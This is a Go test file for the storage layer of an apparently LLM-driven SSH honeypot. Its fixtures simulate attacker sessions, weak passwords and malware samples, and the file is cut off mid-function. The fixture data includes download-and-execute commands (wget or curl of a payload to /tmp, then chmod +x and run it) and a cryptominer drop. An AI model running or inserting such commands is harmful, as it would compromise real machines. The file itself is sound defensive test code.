package store

import (
	"context"
	"database/sql"
	"errors"
	"fmt"
	"slices"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func seedThreeCrossOSSessions(t *testing.T, ctx context.Context, st *Store) (s1ID, s2ID, s3ID string) {
	t.Helper()
	now := time.Now().UTC().Truncate(time.Second)

	var err error
	var new1 bool
	s1ID, new1, err = st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-de",
		SID:           "aaa111",
		Env:           "debian-riscv",
		Hostname:      "rv64-01",
		OS:            "Debian GNU/Linux 13",
		Arch:          "riscv64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:40001",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.1:22",
		StartTime:     now,
		EndTime:       now.Add(12 * time.Second),
		LLMCalls:      2,
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "uname -a", Output: "Linux rv64-01 6.12 riscv64\n", ExitCode: 0},
			{TS: now.Add(time.Second), Kind: "cmd", Input: "cat /proc/cpuinfo", Output: "hart: 0\n", ExitCode: 0},
			{TS: now.Add(2 * time.Second), Kind: "cmd", Input: "wget http://198.51.100.7/x -O /tmp/.x", Output: "saved\n", ExitCode: 0},
			{TS: now.Add(3 * time.Second), Kind: "cmd", Input: "chmod +x /tmp/.x && /tmp/.x", Output: "Exec format error\n", ExitCode: 126},
		},
		Samples: []ingest.Sample{
			{
				TS:      now.Add(2 * time.Second),
				SHA256:  "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
				Size:    4096,
				Op:      "write",
				Path:    "/tmp/.x",
				Command: "wget http://198.51.100.7/x -O /tmp/.x",
				Verdict: `{"status":"analyzed","severity":"hostile","reason":"ELF miner"}`,
			},
		},
	})
	if err != nil || !new1 {
		t.Fatalf("ingest s1: new=%v err=%v", new1, err)
	}

	s2ID, _, err = st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-sol",
		SID:           "bbb222",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:40002",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.2:22",
		StartTime:     now.Add(5 * time.Minute),
		EndTime:       now.Add(5*time.Minute + 2*time.Second),
		Events: []ingest.Event{
			{TS: now.Add(5 * time.Minute), Kind: "cmd", Input: "uname -a", Output: "SunOS sparky-t4 5.11 sun4v\n", ExitCode: 0},
		},
	})
	if err != nil {
		t.Fatalf("ingest s2: %v", err)
	}

	s3ID, _, err = st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "sensor-haiku",
		SID:           "ccc333",
		Env:           "haiku",
		Hostname:      "shredder",
		OS:            "Haiku R1/beta5",
		Arch:          "x86_64",
		User:          "user",
		AuthMethod:    "password",
		Password:      "ArtisanalUnique2026!",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:40003",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.3:22",
		StartTime:     now.Add(10 * time.Minute),
		EndTime:       now.Add(10*time.Minute + 3*time.Second),
		Events: []ingest.Event{
			{TS: now.Add(10 * time.Minute), Kind: "cmd", Input: "apt-get update", Output: "bash: apt-get: command not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest s3: %v", err)
	}
	return s1ID, s2ID, s3ID
}

func TestIngestAlterEgosAndIdempotency(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	s1ID, s2ID, s3ID := seedThreeCrossOSSessions(t, ctx, st)

	dupID, dupNew, err := st.IngestSession(ctx, &ingest.SessionBundle{Sensor: "sensor-de", SID: "aaa111"})
	if err != nil || dupID != s1ID || dupNew {
		t.Fatalf("duplicate ingest mismatch: id=%s new=%v err=%v", dupID, dupNew, err)
	}

	gotS1, err := st.GetSession(ctx, s1ID)
	if err != nil {
		t.Fatalf("get s1: %v", err)
	}
	gotS2, err := st.GetSession(ctx, s2ID)
	if err != nil {
		t.Fatalf("get s2: %v", err)
	}
	if !slices.Contains(gotS2.Badges, "CHAMELEON") || !slices.Contains(gotS2.Badges, "OS-SNOB") {
		t.Fatalf("expected CHAMELEON and OS-SNOB on s2, got %v", gotS2.Badges)
	}
	gotS3, err := st.GetSession(ctx, s3ID)
	if err != nil {
		t.Fatalf("get s3: %v", err)
	}
	if !slices.Contains(gotS3.Badges, "WORLD-TOURIST") {
		t.Fatalf("expected WORLD-TOURIST on s3, got %v", gotS3.Badges)
	}

	p1, err := st.GetPersonality(ctx, gotS1.PersonalityHash)
	if err != nil {
		t.Fatalf("get p1: %v", err)
	}
	foundH2 := false
	for _, ae := range p1.AlterEgos {
		if ae.OtherHash == gotS2.PersonalityHash {
			foundH2 = true
		}
	}
	if !foundH2 || len(p1.AlterEgos) < 2 {
		t.Fatalf("expected alter ego link %s -> %s, got %+v", gotS1.PersonalityHash, gotS2.PersonalityHash, p1.AlterEgos)
	}
}

func TestSearchStatsAwardsAndPreviews(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	s1ID, s2ID, _ := seedThreeCrossOSSessions(t, ctx, st)
	now := time.Now().UTC().Truncate(time.Second)

	found, err := st.ListSessions(ctx, &SessionFilter{Query: "sun4v"})
	if err != nil || len(found) != 1 || found[0].ID != s2ID {
		t.Fatalf("expected FTS match on s2 (%s), got %d err=%v", s2ID, len(found), err)
	}

	batch := &ingest.AuthBatch{
		Sensor:   "sensor-sol",
		Hostname: "sparky-t4",
		OS:       "Oracle Solaris 11.2",
		Attempts: []ingest.AuthAttempt{
			{LocalID: 1, TS: now, RemoteIP: "198.51.100.1", User: "root", Method: "password", Secret: "toor", Accepted: false},
			{LocalID: 2, TS: now, RemoteIP: "198.51.100.1", User: "root", Method: "password", Secret: "123456", Accepted: false},
		},
	}
	if n, err := st.IngestAuthBatch(ctx, batch); err != nil || n != 2 {
		t.Fatalf("ingest auth batch: n=%d err=%v", n, err)
	}
	if n2, err := st.IngestAuthBatch(ctx, batch); err != nil || n2 != 0 {
		t.Fatalf("expected duplicate auth batch to insert 0, got n=%d err=%v", n2, err)
	}

	suspect, err := st.GetSuspect(ctx, "203.0.113.42")
	if err != nil || len(suspect.PassportOSes) != 3 || len(suspect.MoodSwings) != 3 {
		t.Fatalf("unexpected suspect: %+v err=%v", suspect, err)
	}

	stats, err := st.GetStats(ctx)
	if err != nil || stats.TotalSessions != 3 || len(stats.TopCreds) == 0 || len(stats.TopMissingCmds) == 0 {
		t.Fatalf("unexpected stats: %+v err=%v", stats, err)
	}

	awards, err := st.GetAwards(ctx)
	if err != nil || len(awards) == 0 {
		t.Fatalf("expected awards, got %d err=%v", len(awards), err)
	}

	previews, err := st.SessionPreviews(ctx, []string{s1ID, s2ID, "missing"}, 2)
	if err != nil {
		t.Fatalf("session previews: %v", err)
	}
	if got := previews[s1ID]; len(got) != 2 || got[0].Input != "wget http://198.51.100.7/x -O /tmp/.x" ||
		got[1].Input != "chmod +x /tmp/.x && /tmp/.x" {
		t.Fatalf("expected last two s1 commands in execution order, got %+v", got)
	}
	if len(previews["missing"]) != 0 {
		t.Fatalf("expected no preview for unknown session, got %+v", previews["missing"])
	}
	if banner, err := st.HoneypotBanner(ctx, "nowhere", "none"); err != nil || banner != "" {
		t.Fatalf("expected empty banner for unknown honeypot, got %q err=%v", banner, err)
	}

	honeypots, err := st.ListHoneypots(ctx)
	if err != nil || len(honeypots) != 3 {
		t.Fatalf("expected 3 distinct honeypots, got %d err=%v", len(honeypots), err)
	}
	dossier, err := st.GetHoneypotStats(ctx, "sensor-sol", "sparky-t4", "solaris11")
	if err != nil || dossier.TotalSessions != 1 || dossier.OS != "Oracle Solaris 11.2" {
		t.Fatalf("unexpected honeypot dossier: %+v err=%v", dossier, err)
	}
}

func TestPublicKeyLinksAlterEgosAcrossDifferentIPs(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	const pubKey = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl bot@c2"
	now := time.Now().UTC().Truncate(time.Second)

	// Bot 1 on IP A offers pubKey (rejected) then logs in with password on Debian.
	id1, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s-deb",
		SID:           "pk-1",
		Env:           "debian-riscv",
		Hostname:      "rv64-01",
		OS:            "Debian GNU/Linux 13",
		Arch:          "riscv64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-OpenSSH_8.9",
		RemoteIP:      "198.51.100.10",
		StartTime:     now,
		EndTime:       now.Add(4 * time.Second),
		AuthAttempts: []ingest.AuthAttempt{
			{LocalID: 1, TS: now, RemoteIP: "198.51.100.10", User: "root", Method: "publickey", Secret: pubKey, Accepted: false},
			{LocalID: 2, TS: now, RemoteIP: "198.51.100.10", User: "root", Method: "password", Secret: "123456", Accepted: true},
		},
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "cat /proc/cpuinfo", Output: "hart: 0\n"},
		},
	})
	if err != nil {
		t.Fatalf("ingest pk-1: %v", err)
	}

	// Bot 2 on a DIFFERENT IP B uses the exact same SSH pubKey on Solaris with a different script.
	id2, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s-sol",
		SID:           "pk-2",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "publickey",
		PublicKey:     pubKey,
		ClientVersion: "SSH-2.0-Go",
		RemoteIP:      "203.0.113.99",
		StartTime:     now.Add(time.Minute),
		EndTime:       now.Add(time.Minute + 2*time.Second),
		Events: []ingest.Event{
			{TS: now.Add(time.Minute), Kind: "cmd", Input: "uname -a", Output: "SunOS sparky-t4 5.11 sun4v\n"},
		},
	})
	if err != nil {
		t.Fatalf("ingest pk-2: %v", err)
	}

	s1, err := st.GetSession(ctx, id1)
	if err != nil {
		t.Fatalf("get s1: %v", err)
	}
	s2, err := st.GetSession(ctx, id2)
	if err != nil {
		t.Fatalf("get s2: %v", err)
	}
	p1, err := st.GetPersonality(ctx, s1.PersonalityHash)
	if err != nil {
		t.Fatalf("get p1: %v", err)
	}
	linked := false
	for _, ae := range p1.AlterEgos {
		if ae.OtherHash == s2.PersonalityHash && ae.Reason == "shared_pubkey" && ae.Evidence != "" {
			linked = true
		}
	}
	if !linked {
		t.Fatalf("expected shared_pubkey alter-ego link %s <-> %s, got %+v", s1.PersonalityHash, s2.PersonalityHash, p1.AlterEgos)
	}
}

func TestSamplesBrowseFilterAndVerdictRequeue(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	hostileSHA := "1111111111111111111111111111111111111111111111111111111111111111"
	pendingSHA := "2222222222222222222222222222222222222222222222222222222222222222"

	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "sensor-sol",
		SID:       "samp-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		RemoteIP:  "203.0.113.55",
		StartTime: now,
		EndTime:   now.Add(5 * time.Second),
		Samples: []ingest.Sample{
			{
				TS:       now.Add(time.Second),
				SHA256:   hostileSHA,
				Size:     65536,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/tmp/.xmrig",
				Command:  "curl -fsSL http://198.51.100.9/x -o /tmp/.xmrig",
				Verdict:  `{"status":"analyzed","severity":"hostile","reason":"Monero cryptominer","findings":[{"id":"mining/stratum","desc":"Stratum mining pool protocol","crit":5}]}`,
			},
			{
				TS:       now.Add(2 * time.Second),
				SHA256:   pendingSHA,
				Size:     420,
				FileType: "Bash script",
				Op:       "write",
				Path:     "/tmp/drop.sh",
				Command:  "wget http://198.51.100.9/drop.sh -O /tmp/drop.sh",
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest session with samples: %v", err)
	}

	got, err := st.GetSample(ctx, hostileSHA)
	if err != nil {
		t.Fatalf("get sample: %v", err)
	}
	if got.FileType != "ELF 64-bit x86_64" || got.Outcome != "hostile" || len(got.Findings) != 1 {
		t.Fatalf("unexpected sample dossier: %+v", got)
	}
	if len(got.Honeypots) != 1 || len(got.Paths) != 1 || len(got.Commands) != 1 {
		t.Fatalf("expected enriched honeypots/paths/commands, got %+v", got)
	}

	hostileList, err := st.ListSamplesFiltered(ctx, SampleFilter{Outcome: "hostile", Limit: 20})
	if err != nil || len(hostileList) != 1 || hostileList[0].SHA256 != hostileSHA {
		t.Fatalf("hostile filter mismatch: len=%d err=%v", len(hostileList), err)
	}
	pendingList, err := st.ListSamplesFiltered(ctx, SampleFilter{Outcome: "pending", Query: "drop.sh", Limit: 20})
	if err != nil || len(pendingList) != 1 || pendingList[0].SHA256 != pendingSHA {
		t.Fatalf("pending+query filter mismatch: len=%d err=%v", len(pendingList), err)
	}

	hpSamples, err := st.ListSamplesByHoneypot(ctx, "sensor-sol", "sparky-t4", "solaris11", 10)
	if err != nil || len(hpSamples) != 2 {
		t.Fatalf("expected 2 honeypot samples, got %d err=%v", len(hpSamples), err)
	}

	sess, err := st.GetSession(ctx, sid)
	if err != nil || len(sess.SampleViews) != 2 {
		t.Fatalf("expected 2 enriched session sample views, got %d err=%v", len(sess.SampleViews), err)
	}
	if sess.SampleViews[0].Reason != "Monero cryptominer" || sess.SampleViews[0].TotalDrops != 1 || len(sess.SampleViews[0].HoneypotCounts) != 1 {
		t.Fatalf("unexpected session sample view enrichment: %+v", sess.SampleViews[0])
	}

	// Verify retroactive Beamline verdicts update Outcome and Reason directly.
	if err := st.UpdateVerdict(ctx, pendingSHA, `{"status":"analyzed","severity":"suspicious","reason":"Dropper shell script"}`); err != nil {
		t.Fatalf("update verdict: %v", err)
	}
	updated, err := st.GetSample(ctx, pendingSHA)
	if err != nil {
		t.Fatalf("get updated sample: %v", err)
	}
	if updated.Outcome != "suspicious" || updated.Reason != "Dropper shell script" {
		t.Fatalf("expected UpdateVerdict to set suspicious + Beamline reason, got outcome=%s reason=%q", updated.Outcome, updated.Reason)
	}

	// Upload the same hostile sample onto another honeypot and verify cross-honeypot counts.
	_, _, err = st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "sensor-aix",
		SID:       "sample-aix-1",
		Env:       "aix73",
		Hostname:  "p9-lpar01",
		OS:        "IBM AIX 7.3",
		Arch:      "ppc64",
		User:      "root",
		RemoteIP:  "198.51.100.77",
		StartTime: now.Add(time.Minute),
		EndTime:   now.Add(time.Minute + 2*time.Second),
		Samples: []ingest.Sample{
			{
				TS:       now.Add(time.Minute + time.Second),
				SHA256:   hostileSHA,
				Size:     65536,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/tmp/.xmrig",
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest second honeypot session: %v", err)
	}
	sessAfter, err := st.GetSession(ctx, sid)
	if err != nil || len(sessAfter.SampleViews) != 2 {
		t.Fatalf("re-fetch session: len=%d err=%v", len(sessAfter.SampleViews), err)
	}
	if sessAfter.SampleViews[0].TotalDrops != 2 || len(sessAfter.SampleViews[0].HoneypotCounts) != 2 {
		t.Fatalf("expected TotalDrops=2 across 2 honeypots, got %+v", sessAfter.SampleViews[0])
	}
}

func TestMultiPersonaAuthDoesNotCollideAndLinksNearbyTries(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)

	// Two personas on the SAME physical host (same sensor hash) both have local_id=1.
	n1, err := st.IngestAuthBatch(ctx, &ingest.AuthBatch{
		Sensor:   "same-host-hash",
		Hostname: "sparky-t4",
		OS:       "Oracle Solaris 11.2",
		Attempts: []ingest.AuthAttempt{
			{LocalID: 1, TS: now, RemoteIP: "198.51.100.77", User: "root", Method: "password", Secret: "wrong1", Accepted: false},
		},
	})
	if err != nil || n1 != 1 {
		t.Fatalf("ingest persona 1 auth: n=%d err=%v", n1, err)
	}
	n2, err := st.IngestAuthBatch(ctx, &ingest.AuthBatch{
		Sensor:   "same-host-hash",
		Hostname: "puffy-arm64",
		OS:       "OpenBSD 8.0 arm64",
		Attempts: []ingest.AuthAttempt{
			{LocalID: 1, TS: now.Add(-10 * time.Second), RemoteIP: "198.51.100.77", User: "admin", Method: "password", Secret: "admin123", Accepted: false},
			{LocalID: 2, TS: now.Add(-5 * time.Second), RemoteIP: "198.51.100.77", User: "root", Method: "password", Secret: "toor", Accepted: false},
		},
	})
	if err != nil || n2 != 2 {
		t.Fatalf("expected persona 2 auth_attempts not to collide with persona 1, got n=%d err=%v", n2, err)
	}

	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:     "same-host-hash",
		SID:        "openbsd-login-1",
		Env:        "openbsd-arm64",
		Hostname:   "puffy-arm64",
		OS:         "OpenBSD 8.0 arm64",
		Arch:       "arm64",
		User:       "root",
		AuthMethod: "password",
		Password:   "root",
		RemoteIP:   "198.51.100.77",
		StartTime:  now,
		EndTime:    now.Add(2 * time.Second),
		AuthAttempts: []ingest.AuthAttempt{
			{LocalID: 3, TS: now, RemoteIP: "198.51.100.77", User: "root", Method: "password", Secret: "root", Accepted: true},
		},
	})
	if err != nil {
		t.Fatalf("ingest session: %v", err)
	}

	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	if len(sess.AuthAttempts) != 3 {
		t.Fatalf("expected all 3 nearby auth attempts (2 rejected + 1 accepted), got %d: %+v", len(sess.AuthAttempts), sess.AuthAttempts)
	}

	suspect, err := st.GetSuspect(ctx, "198.51.100.77")
	if err != nil {
		t.Fatalf("get suspect: %v", err)
	}
	if len(suspect.RecentAuth) != 4 {
		t.Fatalf("expected 4 total recent auth attempts for suspect IP, got %d", len(suspect.RecentAuth))
	}
}

func TestHoneypotsGroupByPersonalityAcrossNodes(t *testing.T) {
	ctx := context.Background()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	for i, sensor := range []string{"node-a-hash", "node-b-hash"} {
		_, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
			Sensor:    sensor,
			SID:       "rot-" + sensor,
			Env:       "solaris11",
			Hostname:  "sparky-t4",
			OS:        "Oracle Solaris 11.2",
			Arch:      "sparc64",
			User:      "root",
			RemoteIP:  "203.0.113.10",
			StartTime: now.Add(time.Duration(i) * time.Minute),
			EndTime:   now.Add(time.Duration(i)*time.Minute + 3*time.Second),
		})
		if err != nil {
			t.Fatalf("ingest %s: %v", sensor, err)
		}
	}
	// Node A rotates to a second personality with its own virtual hostname.
	if _, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "node-a-hash",
		SID:       "rot-haiku",
		Env:       "haiku",
		Hostname:  "shredder",
		OS:        "Haiku R1/beta5",
		Arch:      "x86_64",
		User:      "user",
		RemoteIP:  "203.0.113.11",
		StartTime: now.Add(5 * time.Minute),
		EndTime:   now.Add(5*time.Minute + 2*time.Second),
	}); err != nil {
		t.Fatalf("ingest haiku: %v", err)
	}

	hps, err := st.ListHoneypots(ctx)
	if err != nil {
		t.Fatalf("list honeypots: %v", err)
	}
	if len(hps) != 2 {
		t.Fatalf("expected 2 per-personality honeypots across rotating nodes, got %d: %+v", len(hps), hps)
	}
	if hps[0].Hostname != "sparky-t4" || hps[0].TotalSessions != 2 {
		t.Fatalf("expected sparky-t4 to aggregate 2 sessions across node-a & node-b, got %+v", hps[0])
	}
}

func TestProtoClassification(t *testing.T) {
	for raw, want := range map[string]string{"styx": "styx", "9P2000": "styx", "9p": "styx", "pgsql": "postgres", "ftp": ""} {
		if got := NormalizeProto(raw); got != want {
			t.Errorf("NormalizeProto(%q) = %q, want %q", raw, got, want)
		}
	}
	for method, want := range map[string]string{"styx/glenda": "styx", "styx": "styx", "styxsh": "ssh", "pgsql/postgres": "postgres", "password": "ssh"} {
		if got := SessionProto(method); got != want {
			t.Errorf("SessionProto(%q) = %q, want %q", method, got, want)
		}
	}
}

func TestRequeueOSPollutedPersonalitiesMigration(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Date(2026, 12, 5, 19, 0, 0, 0, time.UTC)
	haikuSID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "s1", SID: "mig-haiku", Env: "haiku", Hostname: "shredder",
		OS: "Haiku R1/beta5", Arch: "x86_64", User: "user", RemoteIP: "198.51.100.20",
		StartTime: now, EndTime: now.Add(time.Second),
		Events: []ingest.Event{{TS: now, Kind: "cmd", Input: "systemctl status sshd", Output: "not found\n", ExitCode: 127}},
	})
	if err != nil {
		t.Fatalf("ingest haiku: %v", err)
	}
	cleanSID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "s2", SID: "mig-clean", Env: "debian-riscv", Hostname: "rv64-01",
		OS: "Debian GNU/Linux 13", Arch: "riscv64", User: "root", RemoteIP: "198.51.100.21",
		StartTime: now, EndTime: now.Add(time.Second),
		Events: []ingest.Event{{TS: now, Kind: "cmd", Input: "uname -a", Output: "Linux\n"}},
	})
	if err != nil {
		t.Fatalf("ingest clean: %v", err)
	}

	haikuSess, err := st.GetSession(ctx, haikuSID)
	if err != nil {
		t.Fatalf("get haiku session: %v", err)
	}
	cleanSess, err := st.GetSession(ctx, cleanSID)
	if err != nil {
		t.Fatalf("get clean session: %v", err)
	}

	// Simulate pre-fix DB state: one species tainted with "Haiku" + stale env roast, one clean OS-agnostic species.
	if err := st.SaveRoast(ctx, &Personality{
		Hash:          haikuSess.PersonalityHash,
		Name:          "The Haiku Tourist",
		LatinName:     "Botulus haikuus",
		Archetype:     "Lost Bot",
		Roast:         "Demanded systemd on Haiku R1/beta5.",
		DignityScore:  "1/10 — Haiku said no",
		SignatureMove: "Calling systemctl on shredder",
		LLMOSCount:    1,
	}); err != nil {
		t.Fatalf("save polluted roast: %v", err)
	}
	if err := st.SaveEnvRoast(ctx, haikuSess.PersonalityHash, "debian-riscv", "The Haiku Tourist meets Debian", "Confused on Debian."); err != nil {
		t.Fatalf("save stale env roast: %v", err)
	}
	if err := st.SaveRoast(ctx, &Personality{
		Hash:          cleanSess.PersonalityHash,
		Name:          "The Kernel Inspector",
		LatinName:     "Unameus curiousus",
		Archetype:     "Recon Scout",
		Roast:         "Runs uname -a and vanishes.",
		DignityScore:  "4/10 — polite reconnaissance",
		SignatureMove: "uname -a",
		LLMOSCount:    1,
	}); err != nil {
		t.Fatalf("save clean roast: %v", err)
	}

	// Clear the migration marker and run the migration as an upgrading DB would.
	if _, err := st.db.ExecContext(ctx, `DELETE FROM master_meta WHERE key = ?`, osAgnosticSpeciesMigrationKey); err != nil {
		t.Fatalf("clear migration key: %v", err)
	}
	if err := st.requeueOSPollutedPersonalities(ctx); err != nil {
		t.Fatalf("requeue polluted personalities: %v", err)
	}

	polluted, err := st.GetPersonality(ctx, haikuSess.PersonalityHash)
	if err != nil {
		t.Fatalf("get polluted personality: %v", err)
	}
	if polluted.LLMStatus != "pending" || polluted.Roast != "" || polluted.DignityScore != "" {
		t.Fatalf("expected polluted personality to be requeued with cleared roast/dignity, got %+v", polluted)
	}
	var envCount int
	if err := st.db.QueryRowContext(ctx, `SELECT COUNT(*) FROM personality_env_roasts WHERE personality_hash = ?`, haikuSess.PersonalityHash).Scan(&envCount); err != nil {
		t.Fatalf("count env roasts: %v", err)
	}
	if envCount != 0 {
		t.Fatalf("expected stale env roasts cleared for polluted species, got %d", envCount)
	}

	clean, err := st.GetPersonality(ctx, cleanSess.PersonalityHash)
	if err != nil {
		t.Fatalf("get clean personality: %v", err)
	}
	if clean.LLMStatus != "done" || clean.Name != "The Kernel Inspector" || clean.Roast != "Runs uname -a and vanishes." {
		t.Fatalf("clean OS-agnostic personality was unexpectedly altered: %+v", clean)
	}
}

func TestSensorCheckinsAndOnlineOrdering(t *testing.T) {
	ctx := t.Context()
	st, err := Open(ctx, "")
	if err != nil {
		t.Fatalf("open master store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	// Seed an offline host with more sessions than the online ones.
	for i := range 3 {
		if _, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
			Sensor:    "sensor-old",
			SID:       fmt.Sprintf("old-%d", i),
			Env:       "solaris11",
			Hostname:  "sparky-t4",
			OS:        "Oracle Solaris 11.2",
			Arch:      "sparc64",
			User:      "root",
			RemoteIP:  "203.0.113.1",
			LocalAddr: "10.0.0.1:22",
			StartTime: now.Add(-2 * time.Hour),
			EndTime:   now.Add(-2*time.Hour + time.Second),
		}); err != nil {
			t.Fatalf("ingest old session: %v", err)
		}
	}
	// Stale checkin beyond OnlineWindow should NOT mark solaris11 online.
	if err := st.RecordCheckin(ctx, &ingest.Checkin{
		Sensor:     "sensor-old",
		Env:        "solaris11",
		Hostname:   "sparky-t4",
		OS:         "Oracle Solaris 11.2",
		Arch:       "sparc64",
		PublicHost: "198.51.100.1",
		SSHPort:    22,
	}, now.Add(-OnlineWindow-time.Minute)); err != nil {
		t.Fatalf("record stale checkin: %v", err)
	}

	// Online host with 1 session (SSH + Telnet).
	if _, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "sensor-live",
		SID:       "live-1",
		Env:       "ultrix",
		Hostname:  "ds5000-01",
		OS:        "DEC ULTRIX V4.5",
		Arch:      "mips",
		User:      "root",
		RemoteIP:  "203.0.113.2",
		LocalAddr: "10.0.0.2:22",
		StartTime: now.Add(-30 * time.Minute),
		EndTime:   now.Add(-30*time.Minute + time.Second),
	}); err != nil {
		t.Fatalf("ingest ultrix session: %v", err)
	}
	if err := st.RecordCheckin(ctx, &ingest.Checkin{
		Sensor:     "sensor-live",
		Env:        "ultrix",
		Hostname:   "ds5000-01",
		OS:         "DEC ULTRIX V4.5",
		Arch:       "mips",
		PublicHost: "198.51.100.20",
		SSHPort:    22,
		TelnetPort: 23,
	}, now.Add(-30*time.Second)); err != nil {
		t.Fatalf("record live checkin: %v", err)
	}

	// Brand-new online host with 0 sessions yet.
	if err := st.RecordCheckin(ctx, &ingest.Checkin{
		Sensor:     "sensor-fresh",
		Env:        "arcaos",
		Hostname:   "warpgw01",
		OS:         "ArcaOS 5.1.2",
		Arch:       "i386",
		PublicHost: "198.51.100.21",
		SSHPort:    2222,
		TelnetPort: 23,
	}, now.Add(-10*time.Second)); err != nil {
		t.Fatalf("record fresh checkin: %v", err)
	}

	hps, err := st.ListHoneypots(ctx)
	if err != nil {
		t.Fatalf("list honeypots: %v", err)
	}
	if len(hps) != 3 {
		t.Fatalf("expected 3 honeypots (2 online + 1 offline), got %d: %+v", len(hps), hps)
	}
	// Online hosts sort ahead of offline hosts even when offline has more sessions.
	if hps[0].Hostname != "ds5000-01" || !hps[0].Online || len(hps[0].Live) != 1 || hps[0].Live[0].TelnetPort != 23 {
		t.Fatalf("expected ds5000-01 first and online with telnet, got %+v", hps[0])
	}
	if hps[1].Hostname != "warpgw01" || !hps[1].Online || hps[1].TotalSessions != 0 || hps[1].Live[0].SSHPort != 2222 {
		t.Fatalf("expected warpgw01 second and online with 0 sessions, got %+v", hps[1])
	}
	if hps[2].Hostname != "sparky-t4" || hps[2].Online {
		t.Fatalf("expected sparky-t4 last and offline, got %+v", hps[2])
	}

	// Rotating sensor-live from ultrix to haiku takes ultrix offline immediately.
	if err := st.RecordCheckin(ctx, &ingest.Checkin{
		Sensor:     "sensor-live",
		Env:        "haiku",
		Hostname:   "shredder",
		OS:         "Haiku R1/beta5",
		Arch:       "x86_64",
		PublicHost: "198.51.100.20",
		SSHPort:    22,
	}, now); err != nil {
		t.Fatalf("record rotated checkin: %v", err)
	}
	dossier, err := st.GetHoneypotStats(ctx, "", "ds5000-01", "ultrix")
	if err != nil {
		t.Fatalf("get ultrix dossier: %v", err)
	}
	if dossier.Online || len(dossier.Live) != 0 {
		t.Fatalf("expected ultrix offline after sensor rotated away, got %+v", dossier)
	}
	freshDossier, err := st.GetHoneypotStats(ctx, "", "warpgw01", "arcaos")
	if err != nil {
		t.Fatalf("get arcaos dossier: %v", err)
	}
